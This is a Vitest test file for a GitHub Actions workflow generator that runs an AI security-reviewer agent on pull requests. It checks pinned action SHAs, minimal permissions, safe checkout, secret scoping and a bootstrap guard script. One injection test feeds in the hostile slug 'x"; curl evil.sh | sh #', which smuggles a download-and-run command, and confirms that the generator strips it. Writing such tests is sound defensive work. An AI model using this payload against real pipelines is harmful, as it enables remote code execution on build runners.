import { describe, it, expect } from 'vitest';
import { parse } from 'yaml';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  ACTION_PINS,
  BOOTSTRAP_GUARD_SCRIPT,
  WORKFLOW_FORMAT_VERSION,
  generateWorkflow,
  type WorkflowOptions,
} from './workflow.js';

const opts: WorkflowOptions = {
  agentSlug: 'security-reviewer',
  provider: 'openai',
  triggers: ['opened', 'synchronize'],
  postAs: 'github_review',
  ciFailOn: 'critical',
};
type Step = { uses?: string; run?: string; id?: string; if?: string; with?: Record<string, unknown>; env?: Record<string, string>; 'continue-on-error'?: boolean };
const stepsOf = (text: string): Step[] => {
  const doc = parse(text) as { jobs: Record<string, { steps: Step[] }> };
  return Object.values(doc.jobs)[0]!.steps;
};
const findUses = (steps: Step[], name: string) => steps.find((s) => s.uses?.startsWith(name + '@'));

describe('generateWorkflow', () => {
  it('AC-15: the only uses entries are checkout, setup-node and upload-artifact, each pinned to a 40-char SHA', () => {
    const uses = stepsOf(generateWorkflow(opts)).flatMap((s) => (s.uses ? [s.uses] : []));
    expect(uses.length).toBe(3);
    for (const u of uses) expect(u).toMatch(/^actions\/(checkout|setup-node|upload-artifact)@[0-9a-f]{40}(\s|$)/);
    expect(uses.join(' ')).toContain(ACTION_PINS.checkout.sha);
    expect(uses.join(' ')).toContain(ACTION_PINS.setupNode.sha);
    expect(uses.join(' ')).toContain(ACTION_PINS.uploadArtifact.sha);
  });

  it('AC-16: permissions are contents: read, plus pull-requests: write only when post_as is not none', () => {
    const perms = (postAs: WorkflowOptions['postAs']) =>
      (parse(generateWorkflow({ ...opts, postAs })) as { permissions: Record<string, string> }).permissions;
    expect(perms('github_review')).toEqual({ contents: 'read', 'pull-requests': 'write' });
    expect(perms('pr_comment')).toEqual({ contents: 'read', 'pull-requests': 'write' });
    expect(perms('none')).toEqual({ contents: 'read' });
  });

  it('AC-17: checkout uses the base sha with persist-credentials false and never the PR head', () => {
    const text = generateWorkflow(opts);
    const w = findUses(stepsOf(text), 'actions/checkout')!.with!;
    expect(w.ref).toBe('${{ github.event.pull_request.base.sha }}');
    expect(w['persist-credentials']).toBe(false);
    expect(text).not.toMatch(/pull_request\.head\.(sha|ref)/);
    expect(text).not.toContain('pull_request_target');
  });

  it('AC-18: secrets appear only as ${{ secrets.NAME }} with NAME from the provider', () => {
    for (const [provider, name] of [['openai', 'OPENAI_API_KEY'], ['openrouter', 'OPENROUTER_API_KEY']] as const) {
      const text = generateWorkflow({ ...opts, provider });
      const run = stepsOf(text).find((s) => s.run?.includes('agent-runner.mjs'))!;
      expect(run.env).toMatchObject({ GITHUB_TOKEN: '${{ secrets.GITHUB_TOKEN }}', [name]: `\${{ secrets.${name} }}` });
      const other = name === 'OPENAI_API_KEY' ? 'OPENROUTER_API_KEY' : 'OPENAI_API_KEY';
      expect(text).not.toContain(other);
      expect(text).not.toMatch(/ANTHROPIC_API_KEY/);
    }
  });

  it('AC-18: the runner step passes the agent slug and post mode as arguments', () => {
    const run = stepsOf(generateWorkflow({ ...opts, postAs: 'pr_comment' })).find((s) => s.run?.includes('agent-runner.mjs'))!;
    expect(run.run).toContain('--agent security-reviewer');
    expect(run.run).toContain('--post-as pr_comment');
    expect(run.if).toContain("installed == 'true'");
  });

  it('AC-99: setup-node uses node-version 22 and runs before the runner step', () => {
    const steps = stepsOf(generateWorkflow(opts));
    const node = steps.findIndex((s) => s.uses?.startsWith('actions/setup-node@'));
    const runner = steps.findIndex((s) => s.run?.includes('agent-runner.mjs'));
    expect(node).toBeGreaterThanOrEqual(0);
    expect(String(steps[node]!.with!['node-version'])).toBe('22');
    expect(node).toBeLessThan(runner);
  });

  it('AC-67: the upload step is per-attempt, always() and only when the runner is installed', () => {
    const up = findUses(stepsOf(generateWorkflow(opts)), 'actions/upload-artifact')!;
    expect(up.with!.name).toBe('devdigest-result-${{ github.run_attempt }}');
    expect(up.with!.path).toBe('devdigest-result.json');
    expect(up.if).toMatch(/always\(\)/);
    expect(up.if).toContain("installed == 'true'");
  });

  it('AC-104: blocking modes upload with if-no-files-found error and no continue-on-error', () => {
    for (const ciFailOn of ['critical', 'warning', 'any'] as const) {
      const up = findUses(stepsOf(generateWorkflow({ ...opts, ciFailOn })), 'actions/upload-artifact')!;
      expect(up.with!['if-no-files-found']).toBe('error');
      expect(up).not.toHaveProperty('continue-on-error');
    }
  });

  it('AC-104: advisory (never) uploads with warn and continue-on-error true', () => {
    const up = findUses(stepsOf(generateWorkflow({ ...opts, ciFailOn: 'never' })), 'actions/upload-artifact')!;
    expect(up.with!['if-no-files-found']).toBe('warn');
    expect(up['continue-on-error']).toBe(true);
  });

  it('AC-15: triggers become on.pull_request.types, and the format version is the first comment line', () => {
    const text = generateWorkflow({ ...opts, triggers: ['opened', 'reopened'] });
    expect((parse(text) as { on: { pull_request: { types: string[] } } }).on.pull_request.types).toEqual(['opened', 'reopened']);
    expect(text.split('\n')[0]).toMatch(new RegExp(`^#.*\\b${WORKFLOW_FORMAT_VERSION}\\b`));
  });

  it('AC-15: generation is deterministic', () => {
    expect(generateWorkflow(opts)).toBe(generateWorkflow({ ...opts }));
  });

  it('AC-15: hostile agent slugs cannot inject shell or YAML into the workflow', () => {
    const text = generateWorkflow({ ...opts, agentSlug: 'x"; curl evil.sh | sh #' });
    expect(() => parse(text)).not.toThrow();
    expect(text).not.toContain('curl evil.sh');
  });
});

describe('BOOTSTRAP_GUARD_SCRIPT (AC-69)', () => {
  const runGuard = (installRunner: boolean) => {
    const dir = mkdtempSync(join(tmpdir(), 'dd-guard-'));
    try {
      if (installRunner) {
        mkdirSync(join(dir, '.devdigest/runner'), { recursive: true });
        writeFileSync(join(dir, '.devdigest/runner/agent-runner.mjs'), '// runner');
      }
      const out = join(dir, 'gh-output');
      writeFileSync(out, '');
      const stdout = execFileSync('sh', ['-c', BOOTSTRAP_GUARD_SCRIPT], {
        cwd: dir,
        env: { PATH: process.env.PATH ?? '', GITHUB_OUTPUT: out },
        encoding: 'utf8',
      });
      return { stdout, output: readFileSync(out, 'utf8') };
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  };

  it('AC-69: is a non-empty POSIX shell snippet that is also embedded in the workflow', () => {
    expect(BOOTSTRAP_GUARD_SCRIPT.length).toBeGreaterThan(0);
    const guard = stepsOf(generateWorkflow(opts)).find((s) => s.id === 'guard' || s.run?.includes('installed='))!;
    expect(guard.run).toContain(BOOTSTRAP_GUARD_SCRIPT.trim().split('\n')[0]!);
  });

  it('AC-69: runner absent → exit 0, installed=false and the not-installed notice', () => {
    const r = runGuard(false);
    expect(r.output).toContain('installed=false');
    expect(r.stdout).toContain('DevDigest CI not installed on base branch yet');
  });

  it('AC-69: runner present → installed=true', () => {
    expect(runGuard(true).output).toContain('installed=true');
  });
});
